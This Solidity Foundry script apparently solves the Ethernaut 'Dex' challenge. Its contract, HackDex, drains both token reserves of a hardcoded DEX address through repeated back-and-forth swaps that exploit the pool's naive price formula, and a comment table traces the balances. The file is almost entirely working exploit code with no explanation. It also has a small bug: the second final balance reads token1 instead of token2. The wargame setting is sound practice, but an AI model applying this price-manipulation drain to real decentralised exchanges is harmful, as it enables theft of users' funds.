// SPDX-License-Identifier: MIT
pragma solidity 0.8.23;
import { Script } from "lib/forge-std/src/Script.sol";
import { console } from "lib/forge-std/src/console.sol";

interface Dex {
    // token addresses
    function token1() external view returns(address);
    function token2() external view returns(address);
    // swap function
    function swap(address from, address to, uint amount) external;
    function getSwapPrice(address from, address to, uint256 amount) external view returns (uint256);
}

interface Token {
    function balanceOf(address account) external view returns(uint);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address, uint256) external;
    function transferFrom(address, address, uint256) external;
}

contract HackDex is Script {
    Dex dex = Dex(0x58A773583e3D90C7d4596C1ea6b06adF8C4a4A83);
    address player = vm.envAddress("ADDRESS");
    function run() public {
    vm.startBroadcast(vm.envUint("PRIVATE_KEY"));

        //          dex                  user
        // token1   token2          token1   token2
        // 100      100             10      10
        // 110      90              0       20      // swap 1
        // 86       110             24      0       // swap 2
        // 110      80              0       30      // swap 3
        // 69       110             41      0       // swap 4
        // 110      45              0       65      // swap 5

        address token1 = dex.token1();
        address token2 = dex.token2();

        // approve dex to spend tokens
        Token(token1).approve(address(dex), type(uint).max);
        Token(token2).approve(address(dex), type(uint).max);


        while (
            Token(token1).balanceOf(address(dex)) > 0 &&
            Token(token2).balanceOf(address(dex)) > 0
        ) {
            uint playerBalanceToken1 = Token(token1).balanceOf(player);
            uint playerBalanceToken2 = Token(token2).balanceOf(player);

            if (playerBalanceToken1 > 0) {
                uint tokenOut = dex.getSwapPrice(token1, token2, playerBalanceToken1);

                if (tokenOut >= Token(token2).balanceOf(address(dex))) {
                    uint amountIn = (Token(token2).balanceOf(address(dex)) *
                        Token(token1).balanceOf(address(dex))) /
                        Token(token2).balanceOf(address(dex));

                    dex.swap(token1, token2, amountIn);
                } else {
                    dex.swap(token1, token2, playerBalanceToken1);
                }

            } else {
                uint tokenOut = dex.getSwapPrice(token2, token1, playerBalanceToken2);

                if (tokenOut >= Token(token1).balanceOf(address(dex))) {
                    uint amountIn = (Token(token1).balanceOf(address(dex)) *
                        Token(token2).balanceOf(address(dex))) /
                        Token(token1).balanceOf(address(dex));

                    dex.swap(token2, token1, amountIn);
                } else {
                    dex.swap(token2, token1, playerBalanceToken2);
                }
            }
        }
        uint balance1Final = Token(token1).balanceOf(player);

        uint balance2Final = Token(token1).balanceOf(player);

        if (balance1Final > 0) {
            Token(token1).transfer(msg.sender, balance1Final);

        }
        else {
            Token(token2).transfer(msg.sender, balance2Final);
        }
        
        vm.stopBroadcast();

    }
}
